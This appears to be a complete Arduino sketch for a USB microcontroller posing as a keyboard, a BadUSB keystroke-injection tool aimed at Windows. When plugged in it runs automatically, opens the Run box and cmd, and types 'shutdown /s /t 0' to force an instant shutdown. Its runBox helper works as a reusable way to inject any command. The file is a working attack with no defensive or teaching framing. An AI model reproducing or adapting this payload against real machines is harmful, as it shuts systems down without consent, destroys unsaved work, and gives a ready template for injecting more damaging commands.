#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard Keyboard;

void combo(uint8_t modifier, uint8_t k) {
  Keyboard.press(modifier);
  Keyboard.press(k);
  delay(120);
  Keyboard.releaseAll();
}

void runBox(const String& cmd) { // win+R, type cmd, enter
  combo(KEY_LEFT_GUI, 'r');
  delay(350);
  Keyboard.print(cmd);
  delay(80);
  Keyboard.write(KEY_RETURN);
}

void payload() {
  runBox("cmd");
  delay(600); // wait for the cmd to open
  Keyboard.print("shutdown /s /t 0");
  delay(80);
  Keyboard.write(KEY_RETURN);
}

void setup() {
  Keyboard.begin();
  USB.begin();
  delay(2000); // let windows recognize the keyboard first
  payload();
}

void loop() {
  // the script already ran once at startup
}
